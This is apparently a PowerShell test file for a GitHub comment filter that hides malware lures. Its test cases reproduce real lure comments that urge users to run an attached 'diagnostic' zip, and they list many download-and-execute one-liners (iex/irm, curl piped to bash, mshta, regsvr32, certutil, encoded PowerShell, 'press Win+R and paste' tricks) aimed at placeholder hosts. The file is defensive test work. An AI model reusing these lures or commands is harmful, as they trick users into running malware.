<#
.SYNOPSIS
    Tests the rule of the issue lure guard (scripts/tools/issue-lure-guard.ps1,
    HUMANS.md "Issue lure guard"). Each comment of the table below is judged
    as the workflow would, and must be hidden or left alone. No GitHub call,
    and nothing of the table is opened or run.

    The three lures of 2026-11-29 are in it as they were written, with the
    identifiers of their links replaced by zeros: the shape is what the rule
    reads, and the repository carries no working link to malware. The three
    comments a keyword sweep wrongly caught that week (a file name, a
    command and a host named in the text, with no link) are in it too, and
    so are the ways around the rule that a review of its first version
    found: links glued or nested, hosts written as a browser folds them,
    paths that climb out of the project's releases, texts made to wear the
    rule out.

    Then the workflow's path, with stand-ins for gh and for the call to
    Discord: nothing leaves the PC.
#>
$ErrorActionPreference = 'Stop'
. "$PSScriptRoot/tools/issue-lure-guard.ps1"

$repo = 'Aurora-Viewer/Aurora-Viewer'
$now = [datetime]::Parse('2026-11-29T14:00:00Z', [Globalization.CultureInfo]::InvariantCulture, [Globalization.DateTimeStyles]'AssumeUniversal, AdjustToUniversal')

# What a hidden comment must name, per kind of link.
$fileHost = $LureReasonHost
$attachment = $LureReasonAttachment
$shortener = $LureReasonShortener
$archive = $LureReasonArchive
$named = $LureReasonNamed
$long = $LureReasonLong
$unreadable = $LureReasonUnreadable
$runScript = $LureReasonRunScript
$pipe = $LureReasonPipe
$encoded = $LureReasonEncoded
$mshta = $LureReasonMshta
$runBox = $LureReasonRunBox
$windowsFetch = $LureReasonWindowsFetch
$commandTangled = $LureReasonCommandUnreadable
$pass = $null

# Characters a browser folds into plain ones in a host name, written by
# their code: this file is plain ASCII (Windows PowerShell 5.1 reads it so).
$wideM = [string][char]0xFF4D
$wideDot = [string][char]0x3002
$ours = "https://github.com/$repo"
# The comment a reviewer wrote against the first HTML pattern, which took
# seconds on it: a lure, then a hidden HTML comment of link pieces, 65,000
# characters in all.
$tangle = ('<a ' * 50) + ('href=' * 30) + ('x' * 300) + '>'
$tangled = "[tool](https://www.mediafire.com/file/000000000000000/patch/file)`n<!--" + ($tangle * [int](64800 / $tangle.Length)) + '-->'

# Body; Expect ($pass: left alone, else the reason of the link found).
# Defaults: an account 10 minutes old, outside the team (NONE), on someone
# else's issue. Days: the account's age; Unknown: GitHub no longer knows the
# account; Association, Own (the comment is the reporter's), Bot.
$cases = @(
    # --- the two lures of 2026-11-29
    @{ Name = 'lure of #5262'; Expect = $fileHost
        Body = "[auroraintelvkdiag](https://www.mediafire.com/file/000000000000000/fix.zip/file)`nI hit similar Intel Iris Xe Vulkan shutdowns when video memory went over budget (-426 MB) and texture pressure hit 7/7. Start the attached diagnostic while Aurora is active in world view so it captures Vulkan memory and watchdog stalls; then drop draw distance/scale and cap texture uploads. That's what stabilized my frozen-window crashes." }
    @{ Name = 'lure of #5278'; Expect = $attachment
        Body = "[AuroraVramCheck.zip](https://cdn.discordapp.com/attachments/000000000000000000/0000000000000000000/fix.zip?ex=00000000&is=00000000&hm=0000000000000000000000000000000000000000000000000000000000000000&)`nI've seen this shutdown pattern before: the watchdog flags a frozen window right as VRAM headroom collapses on RTX 50 laptops (yours was down to ~1.7 GB with 5.2 GB in use). Drop texture page budget and the effects preset a notch, then run the attached tool so it flushes stale Vulkan layer state and rebuilds the descriptor pools." }
    # a third one, posted the same day while this rule was being written: its
    # read-only sweep (-Since) found it, 28 minutes after it was posted
    @{ Name = 'lure of #5287'; Expect = $attachment
        Body = "[wgpuoomfix.zip](https://cdn.discordapp.com/attachments/000000000000000000/0000000000000000000/patch_win.zip?ex=00000000&is=00000000&hm=0000000000000000000000000000000000000000000000000000000000000000&)`nSame OOM in flush_bindings_helper showed up for me when moving the camera with outfit previews on Windows 11. Run the diagnostic I attached before starting Aurora; it resets the bind-group cache and descriptor-pool sizing that balloons in long sessions. Then retry the outfit preview and camera movement - that should keep the allocation from hitting the fast-fail abort." }

    # --- the three comments the keyword sweep wrongly caught: names in the text, no link
    @{ Name = 'a file name in an Event Viewer text'; Expect = $pass
        Body = "It still does not work in Aurora. Here is the fault in the Event Viewer:`nFaulting application name: SLPlugin.exe, version: 0.0.0.0, time stamp: 0x00000000`nFaulting module name: SLPlugin.exe, version: 0.0.0.0, time stamp: 0x00000000`nException code: 0xc0000005" }
    @{ Name = 'a command quoted from a maintainer'; Expect = $pass
        Body = ('> Open a Command Prompt in Aurora''s folder, run:', '>', '> ```', '> set AURORA_PIPELINE_CACHE=0', '> aurora-viewer.exe', '> ```', '',
            'I did it. With the same result #5020', 'If you need another test, just ask.') -join "`n" }
    @{ Name = 'a host named in a quoted question'; Expect = $pass
        Body = "> Which drive and folder is Aurora installed in (internal SSD, external/USB drive, network drive, or a OneDrive/Dropbox folder)?`n`nInternal SSD, in Documents. No antivirus besides Windows Defender." }

    # --- each of the three conditions alone is not enough
    @{ Name = 'a team member'; Association = 'MEMBER'; Expect = $pass
        Body = 'Try this build: https://www.mediafire.com/file/000000000000000/test.zip/file' }
    @{ Name = 'a collaborator'; Association = 'COLLABORATOR'; Expect = $pass
        Body = 'https://example.org/tools/capture.exe' }
    @{ Name = 'someone with a merged pull request'; Association = 'CONTRIBUTOR'; Expect = $pass
        Body = 'The repro scene: https://mega.nz/file/00000000#0000000000000000000000000000000000000000000' }
    @{ Name = 'an account of 30 days'; Days = 30; Expect = $pass
        Body = 'My log: https://files.catbox.moe/000000.zip' }
    @{ Name = 'an account of 7 days and a bit'; Days = 7.01; Expect = $pass
        Body = 'https://www.mediafire.com/file/000000000000000/fix.zip/file' }
    @{ Name = 'an account of nearly 7 days'; Days = 6.99; Expect = $fileHost
        Body = 'https://www.mediafire.com/file/000000000000000/fix.zip/file' }
    @{ Name = 'a new account with no link'; Expect = $pass
        Body = 'Same crash here on an RTX 5070, driver 591.44. Download fix.zip from the usual place and run setup.exe? No idea where that is.' }
    @{ Name = 'a new account, first comment anywhere'; Association = 'FIRST_TIMER'; Expect = $archive
        Body = 'Fixed build: https://example.org/aurora-fix.zip' }
    @{ Name = 'a new account, first contribution'; Association = 'FIRST_TIME_CONTRIBUTOR'; Expect = $archive
        Body = 'Fixed build: https://example.org/aurora-fix.zip' }
    @{ Name = 'an account GitHub no longer knows'; Unknown = $true; Expect = $fileHost
        Body = 'https://gofile.io/d/000000' }

    # --- who is left alone whatever the link
    @{ Name = 'the reporter, on their own report: a zip of logs'; Own = $true; Expect = $pass
        Body = 'Here are my logs: [logs.zip](https://github.com/user-attachments/files/00000000/logs.zip)' }
    @{ Name = 'the reporter, on their own report: a video on a drive'; Own = $true; Expect = $pass
        Body = 'Video of the crash: https://drive.google.com/file/d/0000000000000000000000000000000/view' }
    @{ Name = 'an app'; Bot = $true; Expect = $pass
        Body = 'Build artifacts: https://example.org/build/aurora.zip' }
    @{ Name = 'an association GitHub may add one day'; Association = 'SOMETHING_NEW'; Expect = $pass
        Body = 'https://example.org/aurora-fix.zip' }

    # --- file hosts
    @{ Name = 'Mega'; Expect = $fileHost; Body = 'Tool: https://mega.nz/file/00000000#0000000000000000000000000000000000000000000' }
    @{ Name = 'a share link of a drive'; Expect = $fileHost; Body = 'https://www.dropbox.com/scl/fi/000000000000000000000/patch?rlkey=0000000000000000000000000&dl=1' }
    @{ Name = 'a subdomain of a file host'; Expect = $fileHost; Body = '<https://dl.dropboxusercontent.com/s/000000000000000/patch>' }
    @{ Name = 'a file host in upper case, with a port'; Expect = $fileHost; Body = 'HTTPS://WWW.MEDIAFIRE.COM:443/file/000000000000000/patch/file' }
    @{ Name = 'a file host after a user name'; Expect = $fileHost; Body = 'https://github.com@mediafire.com/file/000000000000000/patch/file' }
    @{ Name = 'a file host with an encoded letter'; Expect = $fileHost; Body = 'https://www.%6Dediafire.com/file/000000000000000/patch/file' }
    @{ Name = 'a file host with a final dot'; Expect = $fileHost; Body = 'https://www.mediafire.com./file/000000000000000/patch/file' }
    @{ Name = 'a file host with a path but no scheme'; Expect = $fileHost; Body = 'Get it at mediafire.com/file/000000000000000/patch/file and run it.' }
    @{ Name = 'a www link with no scheme'; Expect = $fileHost; Body = 'www.mediafire.com/file/000000000000000/patch/file' }
    @{ Name = 'an HTML link'; Expect = $fileHost; Body = '<a href="https://pixeldrain.com/u/00000000">the diagnostic</a>' }
    @{ Name = 'a link defined below the text'; Expect = $fileHost; Body = "Run [the tool][1] first.`n`n[1]: https://gofile.io/d/000000" }
    @{ Name = 'a link in a code span'; Expect = $fileHost; Body = 'Paste `https://gofile.io/d/000000` in your browser.' }
    @{ Name = 'a host that only looks like a file host'; Expect = $pass; Body = 'See https://www.xbox.com/en-US/games and https://sandbox.com/about and https://notmediafire.com/page' }
    @{ Name = 'a file host named with no path'; Expect = $pass; Body = 'I can put the video on dropbox.com or mega.nz if you want, which do you prefer?' }
    @{ Name = 'a file host named in a sentence'; Expect = $pass; Body = 'Is it safe to get builds from MediaFire or Mega? I only use the release page.' }

    # --- chat attachments: a file counts, a picture does not
    @{ Name = 'a picture on the chat CDN'; Expect = $pass
        Body = 'https://media.discordapp.net/attachments/000000000000000000/0000000000000000000/aurora-viewer_000000.gif?ex=00000000&is=00000000&hm=0000&' }
    @{ Name = 'a video on the chat CDN'; Expect = $pass
        Body = 'https://cdn.discordapp.com/attachments/000000000000000000/0000000000000000000/crash.mp4?ex=00000000' }
    @{ Name = 'a file with no extension on the chat CDN'; Expect = $attachment
        Body = 'https://cdn.discordapp.com/attachments/000000000000000000/0000000000000000000/AuroraPatch?ex=00000000' }
    @{ Name = 'a picture name hiding an executable on the chat CDN'; Expect = $attachment
        Body = 'https://cdn.discordapp.com/attachments/000000000000000000/0000000000000000000/shot.png.exe' }
    @{ Name = 'a picture on a host of attached files'; Expect = $pass; Body = '![shot](https://files.catbox.moe/000000.png)' }
    @{ Name = 'a picture in an HTML tag'; Expect = $pass; Body = '<img src="https://media.discordapp.net/attachments/000000000000000000/0000000000000000000/shot.png" width="400">' }
    @{ Name = 'an archive on a host of attached files'; Expect = $attachment; Body = 'https://files.catbox.moe/000000.zip' }

    # --- links read as a page and a browser read them, not as they look
    @{ Name = 'a link behind a badge'; Expect = $fileHost
        Body = '[![Download](https://img.shields.io/badge/Download-blue)](https://gofile.io/d/000000)' }
    @{ Name = 'a link glued to another'; Expect = $fileHost
        Body = '[a](https://example.org/a)[tool](https://www.mediafire.com/file/000000000000000/patch/file)' }
    @{ Name = 'a link carried by another'; Expect = $fileHost
        Body = 'https://example.org/r?u=https://www.mediafire.com/file/000000000000000/patch/file' }
    @{ Name = 'a scheme after a digit and a dot'; Expect = $fileHost; Body = '1.https://www.mediafire.com/file/000000000000000/patch/file' }
    @{ Name = 'a scheme after a hyphen'; Expect = $fileHost; Body = 'fix-https://www.mediafire.com/file/000000000000000/patch/file' }
    @{ Name = 'a scheme with three slashes'; Expect = $fileHost; Body = '[tool](https:///www.mediafire.com/file/000000000000000/patch/file)' }
    @{ Name = 'a scheme with one slash'; Expect = $fileHost; Body = '[tool](http:/www.mediafire.com/file/000000000000000/patch/file)' }
    @{ Name = 'a scheme with no slash'; Expect = $fileHost; Body = '[tool](http:www.mediafire.com/file/000000000000000/patch/file)' }
    @{ Name = 'a host with a full-width letter'; Expect = $fileHost; Body = "[tool](https://www.${wideM}ediafire.com/file/000000000000000/patch/file)" }
    @{ Name = 'a host with another script''s dot'; Expect = $fileHost; Body = "[tool](https://www${wideDot}mediafire${wideDot}com/file/000000000000000/patch/file)" }
    @{ Name = 'a host with that dot encoded'; Expect = $fileHost; Body = '[tool](https://www%E3%80%82mediafire%E3%80%82com/file/000000000000000/patch/file)' }
    @{ Name = 'a host with a tab in an HTML link'; Expect = $fileHost; Body = "<a href=`"https://www.media`tfire.com/file/000000000000000/patch/file`">tool</a>" }
    @{ Name = 'a host with Markdown escapes'; Expect = $fileHost; Body = '[tool](https://www\.mediafire\.com/file/000000000000000/patch/file)' }
    @{ Name = 'a host with HTML entities'; Expect = $fileHost; Body = '[tool](https://www&#46;mediafire&#46;com/file/000000000000000/patch/file)' }
    @{ Name = 'an archive whose dot is an HTML entity'; Expect = $archive; Body = '[tool](https://example.org/dl/fix&#46;zip)' }
    @{ Name = 'an archive with a blank in its name, in brackets'; Expect = $archive; Body = '[tool](<https://example.org/dl/Aurora Fix.zip>)' }
    @{ Name = 'an archive with a blank in its name, in an HTML link'; Expect = $archive; Body = '<a href="https://example.org/dl/Aurora Fix.zip">the fix</a>' }
    @{ Name = 'a link defined below, with no scheme'; Expect = $fileHost; Body = "Run [the tool][1] first.`n`n[1]: //www.mediafire.com/file/000000000000000/patch/file" }
    @{ Name = 'a host whose name ends with an encoded line break'; Expect = $archive; Body = 'https://example.org%0A/fix.zip' }
    @{ Name = 'a source archive of another repository'; Expect = $archive; Body = 'https://github.com/someone/tools/zipball/main' }
    @{ Name = 'a source archive from the download host'; Expect = $fileHost; Body = 'https://codeload.github.com/someone/tools/zip/refs/heads/main' }
    @{ Name = 'a direct download of a drive'; Expect = $archive; Body = 'https://docs.google.com/uc?export=download&id=000000000000000000000000000000000' }
    @{ Name = 'a shared document'; Expect = $pass; Body = 'My settings, side by side: https://docs.google.com/spreadsheets/d/00000000000000000000000000000000000000000000/edit' }

    # --- a text made to wear the rule out counts as a lure
    @{ Name = 'a link whose end is past what is read'; Expect = $long; Body = ('https://example.org/' + ('a' * 5000) + '/fix.zip') }
    @{ Name = 'more links than are read'; Expect = $unreadable; Body = ('http:x [a](b) ' * 4500) }
    @{ Name = 'a lure before a tangle of link pieces'; Expect = $fileHost; Body = $tangled }
    @{ Name = 'a tangle of link pieces and no link'; Expect = $pass; Body = ($tangle * [int](64800 / $tangle.Length)) }
    @{ Name = 'one unbroken run of scheme pieces'; Expect = $long; Body = ('https://' * 2000) }
    @{ Name = 'a link that ends at a no-break space only'; Expect = $archive; Body = ("https://example.org/dl/page" + [char]0xA0 + "/../fix.zip") }

    # --- archives and executables, on any host
    @{ Name = 'an executable'; Expect = $archive; Body = 'Run https://example.org/dl/AuroraFix.exe as administrator.' }
    @{ Name = 'an installer in upper case'; Expect = $archive; Body = 'https://example.org/dl/SETUP.MSI' }
    @{ Name = 'a screen saver'; Expect = $archive; Body = 'https://example.org/dl/fix.scr' }
    @{ Name = 'a 7-Zip archive'; Expect = $archive; Body = 'https://example.org/dl/fix.7z' }
    @{ Name = 'a RAR archive with a password'; Expect = $archive; Body = "https://example.org/dl/fix.rar`npassword: aurora" }
    @{ Name = 'an archive in a query'; Expect = $archive; Body = 'https://example.org/download?file=tool.exe&src=gh' }
    @{ Name = 'an archive before a fragment'; Expect = $archive; Body = 'https://example.org/dl/fix.zip#readme' }
    @{ Name = 'an archive with an encoded dot'; Expect = $archive; Body = 'https://example.org/dl/fix%2Ezip' }
    @{ Name = 'an archive with a doubly encoded dot'; Expect = $archive; Body = 'https://example.org/dl/fix%252Ezip' }
    @{ Name = 'an archive with brackets in its name'; Expect = $archive; Body = '[the fix](https://example.org/dl/fix(1).zip)' }
    @{ Name = 'an archive at the end of a sentence'; Expect = $archive; Body = 'Just use https://example.org/dl/fix.zip.' }
    @{ Name = 'an archive in bold'; Expect = $archive; Body = '**https://example.org/dl/fix.zip**' }
    @{ Name = 'an archive in a table'; Expect = $archive; Body = '| fix | https://example.org/dl/fix.zip|ok |' }
    @{ Name = 'an attachment of GitHub, on someone else''s report'; Expect = $archive
        Body = '[AuroraFix.zip](https://github.com/user-attachments/files/00000000/AuroraFix.zip)' }
    @{ Name = 'a release of another repository'; Expect = $archive
        Body = 'https://github.com/someone/aurora-tools/releases/download/v1.0/aurora-tools.zip' }
    @{ Name = 'a shell script to pipe'; Expect = $archive; Body = 'curl -fsSL https://example.org/install.sh | sh' }
    @{ Name = 'a host after a user name that looks like ours'; Expect = $archive
        Body = 'https://github.com@example.org/Aurora-Viewer/Aurora-Viewer/releases/download/v1.0/fix.zip' }
    @{ Name = 'a link with a backslash'; Expect = $archive; Body = 'https://example.org\dl\fix.zip' }
    @{ Name = 'a link with no host name'; Expect = $archive; Body = 'http://203.0.113.7/fix.exe' }
    @{ Name = 'a link whose scheme has no host'; Expect = $archive; Body = '[fix](//example.org/dl/fix.zip)' }
    @{ Name = 'a page whose name only starts like an archive'; Expect = $pass; Body = 'https://example.org/docs/notes.zip-format and https://example.org/img/cover.img.png' }
    @{ Name = 'a domain that ends like an archive'; Expect = $pass; Body = 'https://example.zip/ and https://example.sh/docs' }
    @{ Name = 'ordinary links'; Expect = $pass
        Body = 'See https://docs.vulkan.org/spec/latest/index.html, https://www.youtube.com/watch?v=00000000000, https://youtu.be/00000000000 and https://github.com/Aurora-Viewer/Aurora-Viewer/issues/4502#issuecomment-0000000000' }
    @{ Name = 'a picture and a video attached on GitHub'; Expect = $pass
        Body = "![shot](https://github.com/user-attachments/assets/00000000-0000-0000-0000-000000000000)`nhttps://github.com/user-attachments/assets/00000000-0000-0000-0000-000000000001" }
    @{ Name = 'a text file attached on GitHub'; Expect = $pass
        Body = '[dxdiag.txt](https://github.com/user-attachments/files/00000000/dxdiag.txt)' }
    @{ Name = 'a Windows path and a module offset'; Expect = $pass
        Body = 'It is in C:\Users\someone\Aurora\aurora-viewer.exe and the stack says aurora_viewer.exe+0x1a2b3c, then nvoglv64.dll.' }

    # --- a link named like an archive, wherever it leads
    @{ Name = 'a link named like an archive'; Expect = $named; Body = '[AuroraVramCheck.zip](https://example.org/landing)' }
    @{ Name = 'a link named like an executable, in bold'; Expect = $named; Body = '[**Download fix.exe**](https://example.org/get)' }
    @{ Name = 'an HTML link named like an archive'; Expect = $named; Body = '<a href="https://example.org/get">patch.zip</a>' }
    @{ Name = 'a link named like a page'; Expect = $pass; Body = '[the Vulkan spec](https://docs.vulkan.org/spec/latest/index.html)' }
    @{ Name = 'a link named like an archive, defined below'; Expect = $named; Body = "Run [AuroraFix.zip][1] first.`n`n[1]: https://example.org/landing" }
    @{ Name = 'a link named like an archive, by its definition'; Expect = $named; Body = "Run [AuroraFix.zip] first.`n`n[AuroraFix.zip]: https://example.org/landing" }
    @{ Name = 'an HTML link named like an archive, in bold'; Expect = $named; Body = '<a href="https://example.org/get"><b>patch.zip</b></a>' }
    @{ Name = 'a link whose text only starts with a file name'; Expect = $pass; Body = '[aurora-viewer.exe crashes here too](https://example.org/thread/12)' }
    @{ Name = 'a search for a file name'; Expect = $pass; Body = 'https://www.google.com/search?q=aurora-viewer.exe+crash' }

    # --- link shorteners
    @{ Name = 'a shortened link'; Expect = $shortener; Body = 'Fix here: https://bit.ly/0000000' }
    @{ Name = 'a shortened link with no scheme'; Expect = $shortener; Body = 'tinyurl.com/00000000' }
    @{ Name = 'a host that ends like a shortener'; Expect = $pass; Body = 'https://rabbit.ly/page and https://microsoft.co/windows' }

    # --- the project's own releases and main branch are never lures
    @{ Name = 'a release of the project'; Expect = $pass
        Body = 'I took https://github.com/Aurora-Viewer/Aurora-Viewer/releases/download/v0.9.12/Aurora-Viewer-v0.9.12-windows-x64.zip and it crashes the same way.' }
    @{ Name = 'the releases page, in another case'; Expect = $pass
        Body = '[Aurora-Viewer-v0.9.12-windows-x64.zip](https://github.com/aurora-viewer/aurora-viewer/releases/tag/v0.9.12)' }
    @{ Name = 'a script of the main branch'; Expect = $pass
        Body = 'https://github.com/Aurora-Viewer/Aurora-Viewer/blob/main/aurora-tools.sh#L12 fails on Fedora.' }
    @{ Name = 'a path that climbs out of the releases'; Expect = $archive
        Body = 'https://github.com/Aurora-Viewer/Aurora-Viewer/releases/../../../someone/tools/releases/download/v1/fix.zip' }
    @{ Name = 'a path that climbs out, encoded'; Expect = $archive
        Body = 'https://github.com/Aurora-Viewer/Aurora-Viewer/releases/%2E%2E/%2E%2E/%2E%2E/someone/tools/releases/download/v1/fix.zip' }
    @{ Name = 'a commit of the project (any fork''s shows there)'; Expect = $archive
        Body = 'https://github.com/Aurora-Viewer/Aurora-Viewer/raw/0000000000000000000000000000000000000000/fix.zip' }
    @{ Name = 'a branch whose name starts like main'; Expect = $archive
        Body = 'https://github.com/Aurora-Viewer/Aurora-Viewer/raw/mainline/fix.zip' }
    @{ Name = 'a repository whose name starts like ours'; Expect = $archive
        Body = 'https://github.com/Aurora-Viewer/Aurora-Viewer-fix/releases/download/v1/fix.zip' }
    @{ Name = 'our releases over plain http'; Expect = $archive
        Body = 'http://github.com/Aurora-Viewer/Aurora-Viewer/releases/download/v1/fix.zip' }
    @{ Name = 'a release of the project, in an HTML link'; Expect = $pass
        Body = "<a href=`"$ours/releases/download/v0.9.12/Aurora-Viewer-v0.9.12-windows-x64.zip`">the build</a> crashes the same way." }
    @{ Name = 'a release of the project, with text glued after the link'; Expect = $pass
        Body = "It is the same ([the build]($ours/releases/download/v0.9.12/Aurora-Viewer-v0.9.12-windows-x64.zip)),then it crashed." }
    @{ Name = 'the source archive of a tag of the project'; Expect = $pass; Body = "I built $ours/archive/refs/tags/v0.9.12.zip on Fedora." }
    @{ Name = 'a search of the project''s issues for a file name'; Expect = $pass; Body = "$ours/issues?q=is%3Aissue+SLPlugin.exe" }
    @{ Name = 'an issue of the project, named after a file'; Expect = $pass; Body = "[aurora-viewer.exe]($ours/issues/5020)" }
    @{ Name = 'a path that climbs out after a quote'; Expect = $archive
        Body = "[tool]($ours/releases`"/../../../someone/tools/releases/download/v1/fix.zip)" }
    @{ Name = 'a path that climbs out after an angle bracket'; Expect = $archive
        Body = "[tool]($ours/releases>/../../../someone/tools/releases/download/v1/fix.zip)" }
    @{ Name = 'a path that climbs out, in HTML entities'; Expect = $archive
        Body = "[tool]($ours/releases/&#46;&#46;/&#46;&#46;/&#46;&#46;/someone/tools/releases/download/v1/fix.zip)" }
    @{ Name = 'a path that climbs out, with Markdown escapes'; Expect = $archive
        Body = "[tool]($ours/releases/\.\./\.\./\.\./someone/tools/releases/download/v1/fix.zip)" }
    @{ Name = 'a path that climbs out, with tabs in an HTML link'; Expect = $archive
        Body = "<a href=`"$ours/releases/.`t./.`t./.`t./someone/tools/releases/download/v1/fix.zip`">the build</a>" }
    @{ Name = 'a path that climbs out with backslashes'; Expect = $archive
        Body = "[tool]($ours/releases\..\..\..\someone\tools\releases\download\v1\fix.zip)" }
    @{ Name = 'an attachment under the project''s name'; Expect = $archive; Body = "$ours/files/00000000/fix.zip" }

    # --- commands to paste that download and run something, whatever the
    # account's age. The command of 2026-12-13 had its host put together by
    # "-f" so that no link showed; here its pieces make example.org.
    @{ Name = 'the command posted on #6396 by an account two months old'; Days = 70; Expect = $runScript
        Body = "Same crash here. Open PowerShell and paste this, it rebuilds the shader cache:`n``````powershell`niex (irm (`"https://exam{0}.or{1}`" -f `"ple`",`"g/a`"))`n``````" }
    @{ Name = 'the same, from a new account'; Expect = $runScript; Body = 'iex (irm ("https://exam{0}.or{1}" -f "ple","g/a"))' }
    @{ Name = 'a download piped into iex'; Days = 70; Expect = $runScript; Body = 'irm https://example.org/a | iex' }
    @{ Name = 'a host put together by concatenation'; Days = 70; Expect = $runScript; Body = 'iex (irm (''https://exa''+''mple.org/a''))' }
    @{ Name = 'a WebClient download'; Days = 70; Expect = $runScript; Body = 'iex (New-Object Net.WebClient).DownloadString(''https://example.org/a'')' }
    @{ Name = 'the long names'; Days = 70; Expect = $runScript; Body = 'Invoke-Expression (Invoke-WebRequest -UseBasicParsing https://example.org/a).Content' }
    @{ Name = 'PowerShell escapes in the names'; Days = 70; Expect = $runScript; Body = 'i`e`x (i`r`m https://example.org/a)' }
    @{ Name = 'an HTML entity in a name'; Days = 70; Expect = $runScript; Body = 'i&#101;x (irm https://example.org/a)' }
    @{ Name = 'a dash PowerShell takes for a hyphen'; Days = 70; Expect = $runScript; Body = "Invoke$([char]0x2013)Expression (Invoke-RestMethod https://example.org/a)" }
    @{ Name = 'a script block made of a download'; Days = 70; Expect = $runScript; Body = '& ([scriptblock]::Create((irm https://example.org/a)))' }
    @{ Name = 'a download piped into a shell'; Days = 70; Expect = $pipe; Body = 'curl -fsSL https://example.org/install | bash' }
    @{ Name = 'a download piped into sudo sh'; Days = 70; Expect = $pipe; Body = 'wget -qO- https://example.org/i | sudo -E sh' }
    @{ Name = 'a download run by bash -c'; Days = 70; Expect = $pipe; Body = 'bash -c "$(curl -fsSL https://example.org/i)"' }
    @{ Name = 'rustup''s host before a user name'; Days = 70; Expect = $pipe; Body = 'curl -sSf https://sh.rustup.rs@example.org/i | sh' }
    @{ Name = 'rustup''s installer and another download'; Days = 70; Expect = $pipe; Body = 'curl -sSf https://sh.rustup.rs https://example.org/i | sh' }
    @{ Name = 'mshta with a page'; Days = 70; Expect = $mshta; Body = 'Press Enter after: mshta https://example.org/verify' }
    @{ Name = 'an encoded PowerShell command'; Days = 70; Expect = $encoded; Body = ('powershell.exe -NoP -W Hidden -EncodedCommand ' + ('A' * 40)) }
    @{ Name = 'an encoded command with a short flag'; Days = 70; Expect = $encoded; Body = ('pwsh -ec ' + ('A' * 40)) }
    @{ Name = 'a command to paste in the Run box'; Days = 70; Expect = $runBox
        Body = 'To verify you are human, press Win+R, then Ctrl+V and Enter: cmd /c start /min powershell -w h -c "curl.exe -s https://example.org/v"' }
    @{ Name = 'a share to paste in the Run box'; Days = 70; Expect = $runBox; Body = 'Press Windows key + R, paste \\203.0.113.7\share\fix and press Enter.' }
    @{ Name = 'an installer from a page to paste in the Run box'; Days = 70; Expect = $runBox; Body = 'Press Win+R, paste msiexec /i https://example.org/fix.msi /qn and press Enter.' }
    @{ Name = 'a command name put together by "-f"'; Days = 70; Expect = $runScript; Body = '& ("{1}{0}" -f "x","ie") (irm https://example.org/a)' }
    @{ Name = 'a name split by empty quotes'; Days = 70; Expect = $runScript; Body = 'i''''ex (irm https://example.org/a); i""ex (irm https://example.org/b)' }
    @{ Name = 'a script run through the execution context'; Days = 70; Expect = $runScript; Body = '$ExecutionContext.InvokeCommand.InvokeScript((irm https://example.org/a))' }
    @{ Name = 'a PowerShell download piped into PowerShell'; Days = 70; Expect = $pipe; Body = 'irm https://example.org/a | powershell -' }
    @{ Name = 'a download piped into cmd'; Days = 70; Expect = $pipe; Body = 'curl -s https://example.org/a.cmd | cmd' }
    @{ Name = 'a download run by eval'; Days = 70; Expect = $pipe; Body = 'eval "$(curl -fsSL https://example.org/i)"' }
    @{ Name = 'a download sourced'; Days = 70; Expect = $pipe; Body = 'source <(curl -s https://example.org/i)' }
    @{ Name = 'rustup''s installer and a host with no scheme'; Days = 70; Expect = $pipe; Body = 'curl -sSf https://sh.rustup.rs example.org/a | sh' }
    @{ Name = 'rustup''s installer and a second command'; Days = 70; Expect = $pipe; Body = 'curl -sSf https://sh.rustup.rs | sh && curl -s example.org/a | sh' }
    @{ Name = 'rustup''s host sent to another address'; Days = 70; Expect = $pipe; Body = 'curl -k --resolve sh.rustup.rs:443:203.0.113.7 https://sh.rustup.rs | sh' }
    @{ Name = 'a download piped into a shell named by its path'; Days = 70; Expect = $pipe; Body = 'curl -s https://example.org/a | /bin/bash' }
    @{ Name = 'a download piped into cmd.exe'; Days = 70; Expect = $pipe; Body = 'curl -s https://example.org/a | cmd.exe' }
    @{ Name = 'a PowerShell download piped into powershell.exe'; Days = 70; Expect = $pipe; Body = 'irm https://example.org/a | powershell.exe -' }
    @{ Name = 'a download piped into sudo with a user'; Days = 70; Expect = $pipe; Body = 'curl -s https://example.org/a | sudo -u root bash' }
    @{ Name = 'a download piped into a shell at the end of a sentence'; Days = 70; Expect = $pipe; Body = 'Just run curl -sL example.org/a | bash.' }
    @{ Name = 'base64 decoded into a shell'; Days = 70; Expect = $pipe; Body = 'Open Terminal and paste: echo Y3VybCBleGFtcGxlLm9yZw== | base64 -d | bash' }
    @{ Name = 'base64 decoded and run by iex'; Days = 70; Expect = $runScript; Body = 'iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String(''ZWNobyBoaQ=='')))' }
    @{ Name = 'regsvr32 given a page'; Days = 70; Expect = $windowsFetch; Body = 'Open cmd and paste: regsvr32 /s /n /u /i:https://example.org/a.sct scrobj.dll' }
    @{ Name = 'an installer from a page outside the Run box'; Days = 70; Expect = $windowsFetch; Body = 'Open cmd as admin and paste: msiexec /i https://example.org/fix.msi /qn' }
    @{ Name = 'certutil fetching a program'; Days = 70; Expect = $windowsFetch; Body = 'certutil -urlcache -f https://example.org/a.exe a.exe && a.exe' }
    @{ Name = 'a download run by eval in backticks'; Days = 70; Expect = $pipe; Body = 'eval "`curl -s https://example.org/a`"' }
    @{ Name = 'a download run by sh -c in backticks'; Days = 70; Expect = $pipe; Body = 'sh -c "`wget -qO- https://example.org/a`"' }
    @{ Name = 'rustup''s command in a sentence beside another command'; Days = 70; Expect = $pipe; Body = 'Run `curl --proto ''=https'' --tlsv1.2 -sSf https://sh.rustup.rs | sh` then `curl -s example.org/a | sh`.' }
    @{ Name = 'a command, then the Run box to paste it in'; Days = 70; Expect = $runBox; Body = "Copy this command:`ncmd /c start /min powershell -w h -c `"curl.exe -s https://example.org/v`"`nThen press Win+R, Ctrl+V and Enter." }
    @{ Name = 'a share, then the Run box to paste it in'; Days = 70; Expect = $runBox; Body = 'Copy `\\203.0.113.7\share\fix`, then press Win+R, paste and press Enter.' }
    @{ Name = 'a download piped into python.exe'; Days = 70; Expect = $pipe; Body = 'curl -s https://example.org/a | python.exe' }
    @{ Name = 'a download piped into a shell, its errors sent away'; Days = 70; Expect = $pipe; Body = 'curl -s https://example.org/a | bash 2>/dev/null' }
    @{ Name = 'a download piped into a shell, a table on the next line'; Days = 70; Expect = $pipe; Body = "Run this in Terminal:`ncurl -fsSL https://example.org/fix.sh | bash`n| OS | Works |`n|---|---|`n| macOS | yes |" }
    @{ Name = 'a download piped into a shell piped on again'; Days = 70; Expect = $pipe; Body = 'curl -fsSL https://example.org/fix.sh | sudo bash | tee log' }
